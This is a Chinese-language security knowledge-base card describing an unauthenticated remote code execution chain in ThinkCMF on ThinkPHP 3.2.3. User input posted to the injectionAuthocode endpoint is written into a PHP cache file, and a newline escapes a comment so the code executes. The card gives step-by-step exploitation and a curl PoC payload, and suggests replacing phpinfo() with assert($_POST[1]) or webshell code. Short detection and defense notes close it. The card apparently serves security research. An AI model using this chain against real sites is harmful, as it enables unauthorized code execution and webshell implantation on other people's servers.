---
id: web-php-framework-thinkcmf-sp-set-dynamic-config-authocode-s-cache-newline-php-rce
title: ThinkCMF(ThinkPHP 3.2.3) sp_set_dynamic_config 合并 authoCode → S('sp_dynamic_config') 缓存写 PHP 文件：未授权 api/oauth/injectionAuthocode 入口 + %0a 跳出 // 注释，按 md5 缓存文件名直接访问执行
type: scenario
domain: web
path: web/php/framework
technique: thinkcmf-sp-set-dynamic-config-s-cache-newline-php-rce
tags:
- php
- thinkcmf
- thinkphp3
- cache
- webshell
- rce
- code-audit
- unauth
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1306
  verified_at: '2026-12-15T19:41:15+08:00'
  notes: 已对照原文全文及16张图核对：THINK_VERSION=3.2.3、File.class.php set() 的 serialize 与 <?php 换行 // 拼接、sp_set_dynamic_config 的 array_merge+file_put_contents+S(sp_dynamic_config, $configs)、4 处调用点与 api/oauth/injectionAuthocode 代码、curl authoCode=%0apinfo();// 及 md5 文件名 ed182ead0631e95e68e008bc1d3af012 回显 phpinfo 均与原文一致；未实机复现。原文为比赛题目环境，未设 affected_versions。
url: /docs/web/php/framework/web-php-framework-thinkcmf-sp-set-dynamic-config-authocode-s-cache-newline-php-rce/
draft: false
kb_aliases:
- ThinkCMF RCE
- sp_set_dynamic_config
- injectionAuthocode
- ThinkPHP 3.2.3 缓存 getshell
- authoCode 缓存放马
- S() 缓存换行逃逸
- ThinkCMF 前台 getshell
---

## 一句话结论

ThinkCMF 二次开发站（ThinkPHP 3.2.3）里 `sp_set_dynamic_config($data)` 把 `$data` 与现有配置 `array_merge` 后调用 `S("sp_dynamic_config",$configs)` 写文件缓存；ThinkPHP 3.2.3 的 S() File 驱动把 `serialize($value)` 写进 `md5($name).php` 并在前面拼 `<?php\n//` 注释。未授权的 `api/oauth` 控制器 `injectionAuthocode` 直接把 POST 的 `authoCode` 放进 `$configs['authoCode']` 调该函数——`authoCode=%0aphpinfo();//` 的换行使 `phpinfo();//` 跳出 `//` 注释成为可执行 PHP；按 `md5("sp_dynamic_config")` 算出缓存文件名并访问即执行（RCE）。

## 原理

- **框架与版本**：ThinkCMF 基于 ThinkPHP；源码 `yxtedu/Core/ThinkPHP.php` 中 `const THINK_VERSION = '3.2.3'`。
- **S() 文件缓存写 PHP 文件**：`yxtedu/Core/Library/Think/Cache/Driver/File.class.php::set($name,$value,$expire=null)`：
  - `$filename = $this->filename($name)` → Temp 目录 `md5($name).php`；
  - `$data = serialize($value);`（可选 gzcompress / md5 校验）；
  - `$data = "<?php\n//".sprintf('%012d',$expire).$check.$data."\n?>";` 后 `file_put_contents($filename,$data);`。
  - 序列化数据位于 `//` 单行注释之后（且第 19 行写入 PHP 文件）；若数组中某个字符串以换行开头（请求里写 `%0a`），序列化串 `s:N:"<换行>phpinfo();//"` 的换行就让 `phpinfo();//` 落到下一行、跳出注释成为可执行语句，尾部 `";` 被 `//` 注释。
- **ThinkCMF 的 sink**：`sp_set_dynamic_config($data)` 读 `./data/conf/config.php` 的 `$configs`，`$configs=array_merge($configs,$data)`（并把结果 `var_export` 回写 config.php），然后 `sp_clear_cache(); S("sp_dynamic_config",$configs); return $result;`——用户数据被混进 `sp_dynamic_config` 缓存数组写入 S() 缓存文件。
- **未授权入口**：全局搜索 `sp_set_dynamic_config` 调用点，除被删除的 admin/install 目录外还有 4 处（`Api/Controller/OauthController.class.php` 的 setting_post(45)/injectionAuthocode(210)、`Teacher/Controller/AdminCenterController.class.php` setbill_post(156)、`User/Controller/PromotersController.class.php` injectionAuthocode(174)/set_post）；可直接访问的是 api 模块 oauth 控制器的 `injectionAuthocode`：
  ```php
  function injectionAuthocode(){
      $postdata = I('post.');
      $configs['authoCode'] = $postdata['authoCode'];
      sp_set_dynamic_config($configs);
  }
  ```
  ThinkPHP 3.2.3 访问规则 `index.php?g=api&m=oauth&a=injectionAuthocode` 直达该 action。
- **文件名可预测**：S 缓存文件名就是缓存变量名的 md5——本题 `S("sp_dynamic_config",$configs)` 对应 `ed182ead0631e95e68e008bc1d3af012.php`（md5("sp_dynamic_config")），位于 `data/runtime/Temp/`，原文直接浏览器访问该 URL 得到 phpinfo 输出。
- **为什么成立**：ThinkCMF 把“可写动态配置”的业务需求落到 S() 文件缓存上且入口未鉴权；ThinkPHP3 的序列化缓存文件放在 Web 可访问目录、注释可用换行逃逸。

## 触发条件

- ThinkCMF 系站点（二次开发，ThinkPHP 3.2.3），保留 `api/oauth/injectionAuthocode` 且入口未鉴权。
- `sp_set_dynamic_config` 存在、内部调用 `S("sp_dynamic_config",$configs)`（File 缓存驱动），`TEMP_PATH`（如 `data/runtime/Temp/`）在 Web 可访问路径且按 PHP 解析。
- 请求 `g=api&m=oauth&a=injectionAuthocode` 无需登录（原文测的正是该入口）。
- 未被删除 admin/install 目录不影响——本链不依赖它们。

## 利用步骤

1. 确认版本：`grep -ni version yxtedu/Core/ThinkPHP.php` → `const THINK_VERSION = '3.2.3'`；确认 S() File 驱动 set() 仍是第 19 行拼接 `<?php\n//...$data\n?>`（未被修）。
2. 全局搜 `sp_set_dynamic_config` 调用点，确认 `api/oauth/injectionAuthocode` 可直接访问（ThinkPHP3 `g=api&m=oauth&a=...`）。
3. 发 POST：`authoCode=%0aphpinfo();//` 到 `index.php?g=api&m=oauth&a=injectionAuthocode`。
4. 访问缓存文件 `http://target/data/runtime/Temp/ed182ead0631e95e68e008bc1d3af012.php`（md5("sp_dynamic_config")）→ 执行 phpinfo()。
5. 换 payload（如 `%0aassert($_POST[1]);//`、写 webshell 语句）→ getshell/命令执行。

## PoC

```text
curl -d 'authoCode=%0aphpinfo();//' \
  'http://0.0.0.0:8000/index.php?g=api&m=oauth&a=injectionAuthocode'

# 关键：缓存文件名 = md5("sp_dynamic_config")
GET http://0.0.0.0:8000/data/runtime/Temp/ed182ead0631e95e68e008bc1d3af012.php
```

```php
// File.class.php set()（ThinkPHP 3.2.3）
$data = serialize($value);
...
$data = "<?php\n//".sprintf('%012d',$expire).$check.$data."\n?>";
$result = file_put_contents($filename,$data);
```

## 变体与关联

- 关联：`web-php-framework-thinkphp32-fs-cache-php-webshell`——同框架同 sink 的通用卡（ThinkPHP 3.2.3 F()/S() 缓存写 PHP 文件 + S() 换行注释逃逸，触发是业务把输入当缓存值）；本卡为 ThinkCMF 的 `sp_set_dynamic_config`/未授权 `injectionAuthocode` 这一具体入口链。
- 变体：其余 3 处 sp_set_dynamic_config 调用点（OauthController::setting_post、AdminCenterController::setbill_post、PromotersController::injectionAuthocode/set_post）若能访问到同样成立；payload 换 `assert`/写马。
- 边界：injectionAuthocode 被删或加了鉴权则需换调用点；TEMP_PATH 不可 Web 访问时需配合 include/文件包含；缓存驱动改动时逃逸方式不同。

## 检测与防御

- 检测：请求 `?g=api&m=oauth&a=injectionAuthocode` 且 `authoCode` 含 `%0a`/PHP 语句；Temp 目录出现含序列化字符串内嵌换行 PHP 的 `.php` 缓存文件；Web 访问 `data/runtime/Temp/<md5>.php`。
- 防御：升级/修补 ThinkCMF，删除或鉴权动态配置写入入口；禁止 Web 访问 runtime/Temp；不要用 S() 存用户可控数据；WAF 拦 authoCode 中的换行与 PHP 代码。
